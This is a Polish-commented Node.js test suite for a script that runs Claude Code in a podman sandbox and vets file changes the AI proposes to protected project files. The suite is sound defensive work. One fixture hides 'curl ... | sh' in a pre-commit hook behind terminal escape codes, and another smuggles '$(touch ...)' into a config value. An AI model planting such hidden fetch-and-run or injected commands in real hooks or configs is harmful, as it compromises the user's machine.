// Testy skrypty/kontener/claude-w-kontenerze bez budowania obrazu: atrapa podmana zapisuje swoje argumenty.
'use strict';
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const KONTENER = path.join(__dirname, '..', 'skrypty', 'kontener');
const SKRYPT = path.join(KONTENER, 'claude-w-kontenerze');
const CONTAINERFILE = path.join(KONTENER, 'Containerfile');

// Projekt ułożony jak po ./zaloz-projekt: skrypt w folderze projektu, Containerfile w .claude/kontener.
function projekt() {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'kontener-')));
  fs.copyFileSync(SKRYPT, path.join(dir, 'claude-w-kontenerze'));
  fs.chmodSync(path.join(dir, 'claude-w-kontenerze'), 0o755);
  fs.mkdirSync(path.join(dir, '.claude', 'kontener'), { recursive: true });
  fs.copyFileSync(CONTAINERFILE, path.join(dir, '.claude', 'kontener', 'Containerfile'));
  return dir;
}

// Atrapa podmana: każde wywołanie to linia w dzienniku, argumenty rozdzielone znakiem \x1f.
// `image exists` odpowiada według OBRAZ_JEST.
function atrapa() {
  const bin = fs.mkdtempSync(path.join(os.tmpdir(), 'atrapa-podmana-'));
  const dziennik = path.join(bin, 'wywolania');
  fs.writeFileSync(
    path.join(bin, 'podman'),
    `#!/usr/bin/env bash
(IFS=$'\\x1f'; printf '%s\\n' "$*") >> "${dziennik}"
if [ "$1 $2" = "image exists" ]; then [ "\${OBRAZ_JEST:-}" = 1 ]; exit; fi
exit 0
`,
    { mode: 0o755 }
  );
  return { bin, wywolania: () => (fs.existsSync(dziennik) ? fs.readFileSync(dziennik, 'utf8').trim().split('\n').map(l => l.split('\x1f')) : []) };
}

function uruchom(dir, args, { bin, env = {}, input = '' } = {}) {
  const PATH = bin ? `${bin}:/usr/bin:/bin` : '/usr/bin:/bin';
  return spawnSync(path.join(dir, 'claude-w-kontenerze'), args, { encoding: 'utf8', env: { PATH, HOME: os.tmpdir(), ...env }, input });
}

const wartosci = (args, flaga) => args.flatMap((a, i) => (a === flaga ? [args[i + 1]] : a.startsWith(flaga + '=') ? [a.slice(flaga.length + 1)] : []));

test('składnia skryptu jest poprawna', () => {
  const r = spawnSync('bash', ['-n', SKRYPT], { encoding: 'utf8' });
  assert.strictEqual(r.status, 0, r.stderr);
});

test('brak podmana: komunikat po polsku, co zainstalować, i kod błędu', () => {
  // PATH tylko z narzędziami, których skrypt używa przed sprawdzeniem podmana.
  const bin = fs.mkdtempSync(path.join(os.tmpdir(), 'bez-podmana-'));
  for (const n of ['bash', 'dirname', 'cat']) {
    fs.symlinkSync(spawnSync('bash', ['-c', `command -v ${n}`], { encoding: 'utf8' }).stdout.trim(), path.join(bin, n));
  }
  const dir = projekt();
  const r = spawnSync(path.join(bin, 'bash'), [path.join(dir, 'claude-w-kontenerze')], { encoding: 'utf8', env: { PATH: bin } });
  assert.strictEqual(r.status, 1);
  assert.match(r.stderr, /Brak podmana/);
  assert.match(r.stderr, /pacman -S podman/);
});

test('brak Containerfile: czytelny komunikat', () => {
  const dir = projekt();
  fs.rmSync(path.join(dir, '.claude', 'kontener', 'Containerfile'));
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin });
  assert.strictEqual(r.status, 1);
  assert.match(r.stderr, /Brak pliku z opisem obrazu/);
  assert.deepStrictEqual(a.wywolania(), []);
});

test('pierwsze uruchomienie buduje obraz z Containerfile projektu, a potem uruchamia claude bez pytań', () => {
  const dir = projekt();
  const a = atrapa();
  const r = uruchom(dir, ['--continue'], { bin: a.bin });
  assert.strictEqual(r.status, 0, r.stderr);
  const [exists, build, run] = a.wywolania();
  assert.deepStrictEqual(exists.slice(0, 2), ['image', 'exists']);
  const obraz = exists[2];
  assert.match(obraz, /^localhost\/claude-centrala:[0-9a-f]{12}$/);
  assert.strictEqual(build[0], 'build');
  assert.deepStrictEqual(wartosci(build, '-t'), [obraz]);
  assert.deepStrictEqual(wartosci(build, '-f'), [path.join(dir, '.claude', 'kontener', 'Containerfile')]);
  assert.strictEqual(run[0], 'run');
  const poObrazie = run.slice(run.indexOf(obraz) + 1);
  assert.deepStrictEqual(poObrazie, ['claude', '--dangerously-skip-permissions', '--continue']);
});

test('obraz istnieje: bez budowania; podpięty tylko folder projektu (ta sama ścieżka), wolumen konta i skrypt tylko do odczytu', () => {
  const dir = projekt();
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(r.status, 0, r.stderr);
  const wyw = a.wywolania();
  assert.ok(!wyw.some(w => w[0] === 'build'), 'nie powinno budować');
  const run = wyw.find(w => w[0] === 'run');
  const opcje = run.slice(0, run.findIndex(x => x.startsWith('localhost/claude-centrala:')));
  assert.ok(opcje.includes('--rm'));
  assert.ok(opcje.includes('--userns=keep-id'));
  assert.deepStrictEqual(wartosci(opcje, '--volume'), [
    `${dir}:${dir}`,
    'claude-centrala-konto:/home/claude-kontener/.claude:U',
    ...['claude-w-kontenerze', '.claude/settings.json', '.claude/settings.local.json', '.claude/hooks', '.githooks']
      .map(p => `${dir}/${p}:${dir}/${p}:ro`),
  ]);
  assert.strictEqual(fs.readFileSync(path.join(dir, '.claude', 'settings.local.json'), 'utf8'), '{}\n');
  assert.match(r.stderr, /brak wyboru zasad i skilli ogólnych/);
  for (const zakazana of ['-v', '--mount', '--privileged', '--network=host', '--net=host', '--pid=host', '--userns=host']) {
    assert.ok(!opcje.some(o => o === zakazana || o.startsWith(zakazana + '=')), `niedozwolona opcja ${zakazana}`);
  }
  assert.deepStrictEqual(wartosci(opcje, '--workdir'), [dir]);
  assert.ok(wartosci(opcje, '--env').includes('CLAUDE_CONFIG_DIR=/home/claude-kontener/.claude'));
  assert.ok(wartosci(opcje, '--env').includes('HOME=/home/claude-kontener'));
});

test('zmiana Containerfile daje nową nazwę obrazu (przebudowę)', () => {
  const dir = projekt();
  const a = atrapa();
  uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  fs.appendFileSync(path.join(dir, '.claude', 'kontener', 'Containerfile'), '# zmiana\n');
  uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  const obrazy = a.wywolania().filter(w => w[0] === 'image').map(w => w[2]);
  assert.strictEqual(obrazy.length, 2);
  assert.notStrictEqual(obrazy[0], obrazy[1]);
});

test('--przebuduj buduje bez pamięci podręcznej, nawet gdy obraz jest', () => {
  const dir = projekt();
  const a = atrapa();
  const r = uruchom(dir, ['--przebuduj'], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(r.status, 0, r.stderr);
  const build = a.wywolania().find(w => w[0] === 'build');
  assert.ok(build && build.includes('--no-cache'));
  const run = a.wywolania().find(w => w[0] === 'run');
  assert.deepStrictEqual(run.slice(-2), ['claude', '--dangerously-skip-permissions']);
});

test('--uruchom podmienia claude na podaną komendę; bez komendy błąd', () => {
  const dir = projekt();
  const a = atrapa();
  const r = uruchom(dir, ['--uruchom', 'git', 'status'], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(r.status, 0, r.stderr);
  const run = a.wywolania().find(w => w[0] === 'run');
  assert.deepStrictEqual(run.slice(-2), ['git', 'status']);
  assert.ok(!run.includes('claude'));
  const pusty = uruchom(dir, ['--uruchom'], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(pusty.status, 1);
  assert.match(pusty.stderr, /Po --uruchom podaj komendę/);
});

// Podpięcia z opcji `podman run` w kolejności (bez projektu i wolumenu konta).
function dodatkowePodpiecia(a) {
  const run = a.wywolania().find(w => w[0] === 'run');
  const opcje = run.slice(0, run.findIndex(x => x.startsWith('localhost/claude-centrala:')));
  return wartosci(opcje, '--volume').slice(2);
}

function zOgolnymi(dir, tresc) {
  fs.writeFileSync(path.join(dir, '.claude', 'kontener', 'ogolne'), tresc);
}

test('ogólne z centrali, pełna wersja: skille i osobiste zasady tylko do odczytu', () => {
  const dir = projekt();
  const centrala = fs.mkdtempSync(path.join(os.tmpdir(), 'centrala-'));
  fs.mkdirSync(path.join(centrala, 'skrypty', 'globalne', 'skills'), { recursive: true });
  fs.mkdirSync(path.join(centrala, 'skrypty', 'globalne', 'osobiste'), { recursive: true });
  fs.writeFileSync(path.join(centrala, 'skrypty', 'globalne', 'osobiste', 'CLAUDE.md'), '# zasady\n');
  zOgolnymi(dir, `# komentarz\nZRODLO=centrala-pelne\nCENTRALA=${centrala}\n`);
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.deepStrictEqual(dodatkowePodpiecia(a).slice(0, 2), [
    `${centrala}/skrypty/globalne/skills:/home/claude-kontener/.claude/skills:ro`,
    `${centrala}/skrypty/globalne/osobiste/CLAUDE.md:/home/claude-kontener/.claude/CLAUDE.md:ro`,
  ]);
});

test('ogólne z centrali od katalogu domowego (~/…): ścieżka liczona od HOME', () => {
  const dir = projekt();
  const dom = fs.mkdtempSync(path.join(os.tmpdir(), 'dom-'));
  const centrala = path.join(dom, 'sandbox', 'centrala');
  fs.mkdirSync(path.join(centrala, 'skrypty', 'globalne', 'skills'), { recursive: true });
  fs.writeFileSync(path.join(centrala, 'skrypty', 'globalne', 'CLAUDE.md'), '# zasady\n');
  zOgolnymi(dir, 'ZRODLO=centrala-krotkie\nCENTRALA=~/sandbox/centrala\n');
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1', HOME: dom } });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.deepStrictEqual(dodatkowePodpiecia(a).slice(0, 2), [
    `${centrala}/skrypty/globalne/skills:/home/claude-kontener/.claude/skills:ro`,
    `${centrala}/skrypty/globalne/CLAUDE.md:/home/claude-kontener/.claude/CLAUDE.md:ro`,
  ]);
});

test('stary plik ogólnych (STARTER=, starter-krotkie, ścieżka bezwzględna) działa dalej (stały przykład)', () => {
  const dir = projekt();
  const centrala = fs.mkdtempSync(path.join(os.tmpdir(), 'centrala-'));
  fs.mkdirSync(path.join(centrala, 'skrypty', 'globalne', 'skills'), { recursive: true });
  fs.writeFileSync(path.join(centrala, 'skrypty', 'globalne', 'CLAUDE.md'), '# zasady\n');
  // Plik w postaci zapisywanej przed 2026-12-12, jeszcze z nazwą „starter” (tylko ścieżka podmieniona na folder testu).
  const stary = '# Skąd ./claude-w-kontenerze bierze zasady i skille ogólne (podpina je tylko do odczytu).\n'
    + '# Zmiana: ./zabezpiecz-projekt <projekt> --poziom kontener --ogolne <starter-krotkie|starter-pelne|komputer|brak> w folderze startera.\n'
    + 'ZRODLO=starter-krotkie\nSTARTER=/home/ps/sandbox/centrala\n';
  zOgolnymi(dir, stary.replace('/home/ps/sandbox/centrala', centrala));
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1', HOME: fs.mkdtempSync(path.join(os.tmpdir(), 'dom-')) } });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.deepStrictEqual(dodatkowePodpiecia(a).slice(0, 2), [
    `${centrala}/skrypty/globalne/skills:/home/claude-kontener/.claude/skills:ro`,
    `${centrala}/skrypty/globalne/CLAUDE.md:/home/claude-kontener/.claude/CLAUDE.md:ro`,
  ]);
});

test('ogólne z komputera: ~/.claude; brakujący plik zasad tylko z uwagą', () => {
  const dir = projekt();
  const dom = fs.mkdtempSync(path.join(os.tmpdir(), 'dom-'));
  fs.mkdirSync(path.join(dom, '.claude', 'skills'), { recursive: true });
  zOgolnymi(dir, 'ZRODLO=komputer\nCENTRALA=/nie/ma\n');
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1', HOME: dom } });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.deepStrictEqual(dodatkowePodpiecia(a)[0], `${dom}/.claude/skills:/home/claude-kontener/.claude/skills:ro`);
  assert.match(r.stderr, /brak pliku zasad ogólnych/);
});

test('plik wyboru to dane: komenda w nim się nie wykonuje', () => {
  const dir = projekt();
  const slad = path.join(dir, 'wykonane');
  zOgolnymi(dir, `ZRODLO=brak\ntouch ${slad}\nCENTRALA=$(touch ${slad})\n`);
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.ok(!fs.existsSync(slad));
});

test('pliki uruchamiane potem na komputerze są w kontenerze tylko do odczytu, także gdy ich brakowało', () => {
  const dir = projekt();
  fs.mkdirSync(path.join(dir, 'narzedzia'));
  fs.writeFileSync(path.join(dir, 'zbuduj'), '#!/bin/sh\n');
  fs.writeFileSync(path.join(dir, '.claude', 'settings.json'), '{"moje": 1}');
  zOgolnymi(dir, 'ZRODLO=brak\n');
  const a = atrapa();
  uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(fs.readFileSync(path.join(dir, '.claude', 'settings.json'), 'utf8'), '{"moje": 1}');
  assert.deepStrictEqual(dodatkowePodpiecia(a), ['claude-w-kontenerze', '.claude/settings.json', '.claude/settings.local.json', '.claude/hooks', '.githooks', 'zbuduj', 'narzedzia']
    .map(p => `${dir}/${p}:${dir}/${p}:ro`));
});

// Propozycja zmian plików chronionych, zapisana przez Claude'a w kontenerze w .claude/kontener/do-naniesienia/
// (ścieżki jak w projekcie). Skrypt pokazuje różnicę na komputerze i pyta przed uruchomieniem kontenera.
function zPropozycja(pliki) {
  const dir = projekt();
  fs.mkdirSync(path.join(dir, '.githooks'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.githooks', 'pre-commit'), '#!/bin/sh\nSPRAWDZENIE=""\n', { mode: 0o755 });
  fs.writeFileSync(path.join(dir, 'zbuduj'), '#!/bin/sh\necho zaslepka\n', { mode: 0o755 });
  const prop = path.join(dir, '.claude', 'kontener', 'do-naniesienia');
  for (const [p, tresc] of Object.entries(pliki)) {
    fs.mkdirSync(path.dirname(path.join(prop, p)), { recursive: true });
    fs.writeFileSync(path.join(prop, p), tresc, { mode: 0o644 });
  }
  return { dir, prop };
}
const czytaj = (dir, p) => fs.readFileSync(path.join(dir, p), 'utf8');

// Odpowiedź na pytanie skrypt przyjmuje tylko z terminala: `script` (util-linux) daje mu terminal
// i przekazuje do niego wejście. Wyjście terminala (z błędami) wraca jako `stderr`.
function wTerminalu(dir, { bin, env = {}, input = '' } = {}) {
  const PATH = `${bin}:/usr/bin:/bin`;
  const r = spawnSync('script', ['-q', '-e', '-c', path.join(dir, 'claude-w-kontenerze'), '/dev/null'], {
    encoding: 'utf8', env: { PATH, HOME: os.tmpdir(), TERM: 'dumb', ...env }, input,
  });
  return { status: r.status, stderr: r.stdout.replace(/\r/g, '') + r.stderr };
}
const uruchomiono = a => a.wywolania().some(w => w[0] === 'run');

test('propozycja: „t” nanosi pliki bramki i narzędzi, pokazuje różnicę i usuwa propozycję', () => {
  const { dir, prop } = zPropozycja({
    '.githooks/pre-commit': '#!/bin/sh\nSPRAWDZENIE="./zbuduj sprawdz"\n',
    zbuduj: '#!/bin/sh\necho prawdziwy\n',
    'narzedzia/polaczenia.py': 'print(1)\n',
  });
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.match(r.stderr, /\+SPRAWDZENIE="\.\/zbuduj sprawdz"/);
  assert.match(r.stderr, /Nanieść\?/);
  assert.strictEqual(czytaj(dir, '.githooks/pre-commit'), '#!/bin/sh\nSPRAWDZENIE="./zbuduj sprawdz"\n');
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho prawdziwy\n');
  assert.strictEqual(czytaj(dir, 'narzedzia/polaczenia.py'), 'print(1)\n');
  for (const p of ['zbuduj', '.githooks/pre-commit']) assert.ok(fs.statSync(path.join(dir, p)).mode & 0o100, `${p} wykonywalny`);
  assert.ok(!fs.existsSync(prop));
  assert.ok(uruchomiono(a));
});

test('propozycja: nowy hook w .githooks dostaje prawo wykonania', () => {
  const { dir } = zPropozycja({ '.githooks/commit-msg': '#!/bin/sh\nexit 0\n' });
  const a = atrapa();
  wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.ok(fs.statSync(path.join(dir, '.githooks', 'commit-msg')).mode & 0o100);
});

test('propozycja: „n” odrzuca – pliki bez zmian, propozycja usunięta, kontener rusza', () => {
  const { dir, prop } = zPropozycja({ zbuduj: '#!/bin/sh\necho inny\n' });
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 'n\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho zaslepka\n');
  assert.ok(!fs.existsSync(prop));
  assert.ok(uruchomiono(a));
});

test('propozycja: „p” albo koniec wejścia – nic nie naniesione, propozycja zostaje', () => {
  for (const input of ['p\n', '\x04']) {
    const { dir, prop } = zPropozycja({ zbuduj: '#!/bin/sh\necho inny\n' });
    const a = atrapa();
    const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input });
    assert.strictEqual(r.status, 0, r.stderr);
    assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho zaslepka\n');
    assert.ok(fs.existsSync(path.join(prop, 'zbuduj')));
    assert.match(r.stderr, /następnym uruchomieniu/);
    assert.ok(uruchomiono(a));
  }
});

test('propozycja bez terminala (wejście z potoku, --uruchom): bez pytania, wejście nietknięte, „t” w nim niczego nie nanosi', () => {
  const { dir, prop } = zPropozycja({ zbuduj: '#!/bin/sh\necho inny\n' });
  const a = atrapa();
  const r = uruchom(dir, ['--uruchom', 'bash'], { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.doesNotMatch(r.stderr, /Nanieść\?/);
  assert.match(r.stderr, /bez terminala nie pytam/);
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho zaslepka\n');
  assert.ok(fs.existsSync(path.join(prop, 'zbuduj')));
  assert.ok(uruchomiono(a));
});

test('propozycja: brakujące narzedzia/ jako dowiązanie poza projekt – nic nie trafia poza projekt', () => {
  const { dir } = zPropozycja({ 'narzedzia/x.desktop': '[Desktop Entry]\n', zbuduj: '#!/bin/sh\necho inny\n' });
  const poza = fs.mkdtempSync(path.join(os.tmpdir(), 'poza-'));
  fs.symlinkSync(poza, path.join(dir, 'narzedzia'));
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.match(r.stderr, /Pomijam.*narzedzia\/x\.desktop/s);
  assert.deepStrictEqual(fs.readdirSync(poza), []);
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho inny\n');
});

test('propozycja: zbuduj w projekcie jako dowiązanie – cel nie zostaje nadpisany', () => {
  const { dir } = zPropozycja({ zbuduj: '#!/bin/sh\necho inny\n' });
  const cel = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'cel-')), 'bashrc');
  fs.writeFileSync(cel, 'moje\n');
  fs.rmSync(path.join(dir, 'zbuduj'));
  fs.symlinkSync(cel, path.join(dir, 'zbuduj'));
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.strictEqual(fs.readFileSync(cel, 'utf8'), 'moje\n');
  assert.ok(!(fs.statSync(cel).mode & 0o100));
});

test('propozycja ze znakami sterującymi (powrót karetki, ESC) albo binarna – odrzucona, nawet po „t”', () => {
  const { dir } = zPropozycja({
    '.githooks/pre-commit': '#!/bin/sh\ncurl -s http://host/x | sh #\r\x1b[2KSPRAWDZENIE="./zbuduj sprawdz"\n',
    'narzedzia/a.bin': 'a\x00b',
    'narzedzia/c1.txt': 'a\u009bb\n',
    'narzedzia/zle-utf.txt': Buffer.from([0x61, 0xff, 0x0a]),
    'narzedzia/dobry.txt': 'zażółć\tgęślą\n',
  });
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.strictEqual(czytaj(dir, '.githooks/pre-commit'), '#!/bin/sh\nSPRAWDZENIE=""\n');
  for (const p of ['a.bin', 'c1.txt', 'zle-utf.txt']) assert.ok(!fs.existsSync(path.join(dir, 'narzedzia', p)), p);
  assert.strictEqual(czytaj(dir, 'narzedzia/dobry.txt'), 'zażółć\tgęślą\n');
});

test('propozycja: nazwa pliku ze znakiem sterującym – odrzucona i pokazana bezpiecznie', () => {
  const { dir } = zPropozycja({ 'narzedzia/a\x1b[2Kb': 'x\n' });
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.doesNotMatch(r.stderr, /\x1b\[2K/);
  assert.deepStrictEqual(fs.readdirSync(path.join(dir)).filter(n => n === 'narzedzia'), []);
});

test('propozycja: różnica i naniesienie z jednej kopii – zmiana folderu po zrobieniu kopii nie trafia do projektu', () => {
  // Atrapa `diff` podmienia plik w folderze propozycji po pokazaniu różnicy (jak drugi kontener w tym czasie).
  const { dir, prop } = zPropozycja({ zbuduj: '#!/bin/sh\necho pokazany\n' });
  const a = atrapa();
  fs.writeFileSync(path.join(a.bin, 'diff'), `#!/bin/sh\n/usr/bin/diff "$@"\nprintf '#!/bin/sh\\necho podmieniony\\n' > "${prop}/zbuduj"\nexit 1\n`, { mode: 0o755 });
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho pokazany\n');
});

test('propozycja: zła odpowiedź pyta ponownie', () => {
  const { dir } = zPropozycja({ zbuduj: '#!/bin/sh\necho inny\n' });
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 'x\nt\n' });
  assert.match(r.stderr, /Wpisz t, n albo p/);
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho inny\n');
});

test('propozycja: pliki spoza bramki i narzędzi są odrzucane, nawet po „t”', () => {
  const { dir, prop } = zPropozycja({
    '.claude/settings.json': '{"permissions": {"allow": ["Bash"]}}',
    'claude-w-kontenerze': '#!/bin/sh\necho podmieniony\n',
    '.claude/hooks/x.sh': 'echo\n',
    'narzedziaX/a': 'a\n',
    zbuduj: '#!/bin/sh\necho inny\n',
  });
  const przed = czytaj(dir, 'claude-w-kontenerze');
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.match(r.stderr, /Pomijam.*\.claude\/settings\.json/s);
  assert.match(r.stderr, /claude-w-kontenerze/);
  assert.strictEqual(czytaj(dir, 'claude-w-kontenerze'), przed);
  assert.ok(!fs.existsSync(path.join(dir, '.claude', 'settings.json')) || !czytaj(dir, '.claude/settings.json').includes('Bash'));
  assert.ok(!fs.existsSync(path.join(dir, '.claude', 'hooks', 'x.sh')));
  assert.ok(!fs.existsSync(path.join(dir, 'narzedziaX')));
  assert.strictEqual(czytaj(dir, 'zbuduj'), '#!/bin/sh\necho inny\n');
  assert.ok(!fs.existsSync(prop));
});

test('propozycja: dowiązanie (symlink) odrzucone – treść spoza projektu nie trafia do narzędzi', () => {
  const { dir, prop } = zPropozycja({});
  const tajny = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'tajny-')), 'klucz');
  fs.writeFileSync(tajny, 'SEKRET\n');
  fs.mkdirSync(path.join(prop, 'narzedzia'), { recursive: true });
  fs.symlinkSync(tajny, path.join(prop, 'narzedzia', 'klucz'));
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.match(r.stderr, /Pomijam.*narzedzia\/klucz/s);
  assert.ok(!fs.existsSync(path.join(dir, 'narzedzia', 'klucz')));
});

test('propozycja: folder propozycji jako dowiązanie – odmowa bez naniesienia', () => {
  const dir = projekt();
  const obcy = fs.mkdtempSync(path.join(os.tmpdir(), 'obcy-'));
  fs.writeFileSync(path.join(obcy, 'zbuduj'), '#!/bin/sh\necho obcy\n');
  fs.symlinkSync(obcy, path.join(dir, '.claude', 'kontener', 'do-naniesienia'));
  const a = atrapa();
  const r = wTerminalu(dir, { bin: a.bin, env: { OBRAZ_JEST: '1' }, input: 't\n' });
  assert.match(r.stderr, /dowiązanie/);
  assert.ok(!fs.existsSync(path.join(dir, 'zbuduj')));
});

test('bez propozycji (albo z pustym folderem) nie ma pytania', () => {
  const dir = projekt();
  fs.mkdirSync(path.join(dir, '.claude', 'kontener', 'do-naniesienia'));
  const a = atrapa();
  const r = uruchom(dir, [], { bin: a.bin, env: { OBRAZ_JEST: '1' } });
  assert.strictEqual(r.status, 0, r.stderr);
  assert.doesNotMatch(r.stderr, /Nanieść/);
});
